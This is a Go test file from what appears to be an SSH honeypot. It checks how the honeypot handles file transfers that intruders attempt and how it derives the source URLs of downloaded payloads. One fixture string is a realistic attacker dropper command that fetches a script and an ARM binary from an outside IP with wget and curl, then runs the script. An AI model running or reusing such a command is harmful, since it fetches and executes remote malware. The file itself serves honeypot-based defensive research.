package holodeck

import (
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/store"
	"github.com/tstromberg/confuSSHion/pkg/vfs"
)

// TestHarvestAfterTransfer checks that a URL a simulated program asked for
// is not fetched again, unless the program did not get the payload by its
// own or the intruder's choice.
func TestHarvestAfterTransfer(t *testing.T) {
	const url = "http://185.221.64.112/bot"
	for _, tt := range []struct {
		tool, status string
		again        bool
	}{
		{"curl", "200 OK", false},
		{"wget", "404 Not Found", false},
		{"wget", "connection timed out", false},
		{"curl", "200 OK, cut short", false},
		{"curl", "302 Found", true},
		{"wget-head", "200 OK", true},
		{"wget", vfs.OutboundDisabled, true},
		{"wget", vfs.TransferAbandoned, true},
	} {
		fetcher := &fakeURLFetcher{}
		h := New(Config{Fetcher: fetcher, OnSample: func(string, string, []byte, []byte) {}})
		h.flushTransfers(t.Context(), &store.Session{SID: "s"}, transferBatch{items: []vfs.Transfer{{Tool: tt.tool, Target: url, Status: tt.status}}})
		h.harvestInputURLs(t.Context(), nil, tt.tool+" "+url, "", 0)
		h.WaitURLFetches()
		if got := len(fetcher.fetched()) == 1; got != tt.again {
			t.Errorf("after %s %q, fetched again = %v, want %v", tt.tool, tt.status, got, tt.again)
		}
	}
}

func TestDeriveSourceURL(t *testing.T) {
	const drop = "cd /tmp; wget http://185.221.64.112/m.sh; curl -O http://185.221.64.112/b/arm7?x=1; sh m.sh"
	for _, tt := range []struct{ cmd, path, want string }{
		{drop, "/tmp/m.sh", "http://185.221.64.112/m.sh"},
		{drop, "/tmp/arm7", "http://185.221.64.112/b/arm7?x=1"},
		{drop, "/tmp/.sdhelper", ""}, // unpacked by the script, not served at its URL
		{"scp -t /tmp/x", "/tmp/x", "scp://203.0.113.9/tmp/x"},
		{"sftp", "/tmp/x", "sftp://203.0.113.9/tmp/x"},
	} {
		if got := deriveSourceURL(tt.cmd, "203.0.113.9", tt.path); got != tt.want {
			t.Errorf("deriveSourceURL(%q, %q) = %q, want %q", tt.cmd, tt.path, got, tt.want)
		}
	}
}
